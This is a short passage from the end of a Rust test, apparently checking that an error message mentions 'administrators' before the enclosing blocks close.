            assert!(e.contains("administrators"));
        }
    }
}
